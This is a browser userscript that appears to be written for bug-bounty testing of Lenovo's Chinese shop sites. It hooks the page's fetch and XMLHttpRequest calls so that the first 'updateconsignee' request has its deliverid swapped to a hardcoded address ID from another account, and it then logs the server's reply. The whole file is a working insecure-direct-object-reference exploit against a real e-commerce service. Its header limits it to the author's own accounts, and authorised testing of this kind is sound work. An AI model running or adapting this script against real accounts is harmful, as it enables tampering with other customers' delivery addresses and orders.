// ==UserScript==
// @name         Lenovo IDOR test (own A/B accounts only)
// @namespace    muse-src-digging
// @version      1.1
// @description  One-shot: swap deliverid in the page's own updateconsignee request to the second own account's test address. Disable after the test.
// @match        https://mbuy.lenovo.com.cn/*
// @match        https://buy.lenovo.com.cn/*
// @match        https://www.lenovo.com.cn/*
// @match        https://i.lenovo.com.cn/*
// @run-at       document-start
// @grant        unsafeWindow
// ==/UserScript==
(function () {
  'use strict';
  var TARGET_ID = '12485806'; // second own account's test address
  var swapped = false;
  var w = unsafeWindow;

  function note(msg) {
    try { console.log('[lenovo-idor] ' + msg); } catch (e) {}
    try { w.__lenovoIdorTest = msg; } catch (e) {}
  }

  // Returns {body, changed, from} handling string / URLSearchParams / FormData / JSON.
  function swapBody(body) {
    if (body == null) return { body: body, changed: false, from: null };
    if (typeof body === 'string') {
      var m = body.match(/deliverid=(\d+)/);
      if (m) {
        if (m[1] === TARGET_ID) return { body: body, changed: false, from: m[1] };
        return { body: body.replace(/deliverid=\d+/, 'deliverid=' + TARGET_ID), changed: true, from: m[1] };
      }
      try {
        var j = JSON.parse(body);
        if (j && (j.deliverid != null || j.deliverId != null)) {
          var key = j.deliverid != null ? 'deliverid' : 'deliverId';
          var fromJ = String(j[key]);
          if (fromJ === TARGET_ID) return { body: body, changed: false, from: fromJ };
          j[key] = TARGET_ID;
          return { body: JSON.stringify(j), changed: true, from: fromJ };
        }
      } catch (e) {}
      return { body: body, changed: false, from: null };
    }
    if (typeof URLSearchParams !== 'undefined' && body instanceof URLSearchParams) {
      var cur = body.get('deliverid');
      if (cur == null) return { body: body, changed: false, from: null };
      if (cur === TARGET_ID) return { body: body, changed: false, from: cur };
      var copy = new URLSearchParams(body.toString());
      copy.set('deliverid', TARGET_ID);
      return { body: copy, changed: true, from: cur };
    }
    if (typeof FormData !== 'undefined' && body instanceof FormData) {
      var curF = body.get('deliverid');
      if (curF == null) return { body: body, changed: false, from: null };
      if (String(curF) === TARGET_ID) return { body: body, changed: false, from: String(curF) };
      var fd = new FormData();
      body.forEach(function (v, k) { fd.append(k, k === 'deliverid' ? TARGET_ID : v); });
      return { body: fd, changed: true, from: String(curF) };
    }
    return { body: body, changed: false, from: null };
  }

  function swapUrl(url) {
    var s = String(url);
    var m = s.match(/([?&]deliverid=)(\d+)/);
    if (!m) return { url: s, changed: false, from: null };
    if (m[2] === TARGET_ID) return { url: s, changed: false, from: m[2] };
    return { url: s.replace(/([?&]deliverid=)\d+/, '$1' + TARGET_ID), changed: true, from: m[2] };
  }

  var origFetch = w.fetch;
  if (origFetch) {
    w.fetch = function (input, init) {
      try {
        var url = typeof input === 'string' ? input : (input && input.url) || '';
        if (!swapped && String(url).indexOf('updateconsignee') !== -1) {
          var u = swapUrl(url);
          var b = swapBody(init && init.body);
          if (u.changed || b.changed) {
            swapped = true;
            if (typeof input === 'string') input = u.url;
            else if (u.changed) input = new Request(u.url, input);
            if (b.changed) init = Object.assign({}, init, { body: b.body });
            note('fetch swapped deliverid ' + (b.from || u.from) + ' -> ' + TARGET_ID);
          } else {
            note('fetch saw updateconsignee but no deliverid to swap (from=' + (b.from || u.from) + '); NOT swapped');
          }
        }
      } catch (e) { note('fetch hook error: ' + e); }
      var p = origFetch.call(this, input, init);
      if (swapped && p && p.then) {
        p.then(function (r) {
          try { r.clone().text().then(function (t) { note('response: ' + t.slice(0, 300)); }); } catch (e) {}
        }).catch(function () {});
      }
      return p;
    };
  }

  var origOpen = w.XMLHttpRequest.prototype.open;
  var origSend = w.XMLHttpRequest.prototype.send;
  w.XMLHttpRequest.prototype.open = function (method, url) {
    this.__idorUrl = url;
    return origOpen.apply(this, arguments);
  };
  w.XMLHttpRequest.prototype.send = function (body) {
    try {
      if (!swapped && String(this.__idorUrl || '').indexOf('updateconsignee') !== -1) {
        var b = swapBody(body);
        if (b.changed) {
          swapped = true;
          body = b.body;
          note('xhr swapped deliverid ' + b.from + ' -> ' + TARGET_ID);
          this.addEventListener('load', function () {
            note('xhr response: ' + String(this.responseText || '').slice(0, 300));
          });
        } else {
          note('xhr saw updateconsignee but no deliverid to swap (from=' + b.from + '); NOT swapped');
        }
      }
    } catch (e) { note('xhr hook error: ' + e); }
    return origSend.call(this, body);
  };

  note('armed, target ' + TARGET_ID + ', one-shot');
})();
